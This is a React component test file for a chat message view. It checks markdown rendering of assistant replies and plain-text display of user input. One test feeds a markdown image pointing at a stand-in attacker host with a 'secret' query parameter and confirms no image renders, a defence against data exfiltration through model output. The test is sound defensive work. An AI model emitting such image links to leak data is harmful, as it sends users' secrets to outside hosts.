import { render, screen } from '@testing-library/react'
import { describe, expect, it } from 'vitest'
import ChatMessage from './ChatMessage'

describe('ChatMessage', () => {
  it('renders GFM tables, headings and lists from the assistant', () => {
    const content = [
      '## 승인 기준',
      '',
      '| 금액 | 승인자 |',
      '| --- | --- |',
      '| 60만원 이상 | 위원장 |',
      '',
      '- 첫째',
      '- ~~취소~~'
    ].join('\n')
    render(<ChatMessage message={{ id: 'a', role: 'assistant', content }} />)
    expect(screen.getByRole('heading', { name: '승인 기준' })).toBeInTheDocument()
    expect(screen.getByRole('table')).toBeInTheDocument()
    expect(screen.getByRole('cell', { name: '위원장' })).toBeInTheDocument()
    expect(screen.getAllByRole('listitem')).toHaveLength(2)
    expect(screen.getByText('취소').tagName).toBe('DEL')
  })

  it('never renders images, so model output cannot make the browser fetch a URL', () => {
    const content = '앞 ![leak](https://evil.example/x.png?d=secret) 뒤'
    const { container } = render(<ChatMessage message={{ id: 'a', role: 'assistant', content }} />)
    expect(container.querySelector('img')).toBeNull()
    expect(container.innerHTML).not.toContain('evil.example')
    expect(screen.getByText(/앞/)).toBeInTheDocument()
  })

  it('shows the user question as plain text, not markdown', () => {
    render(<ChatMessage message={{ id: 'u', role: 'user', content: '**굵게?**' }} />)
    expect(screen.getByText('**굵게?**')).toBeInTheDocument()
  })
})
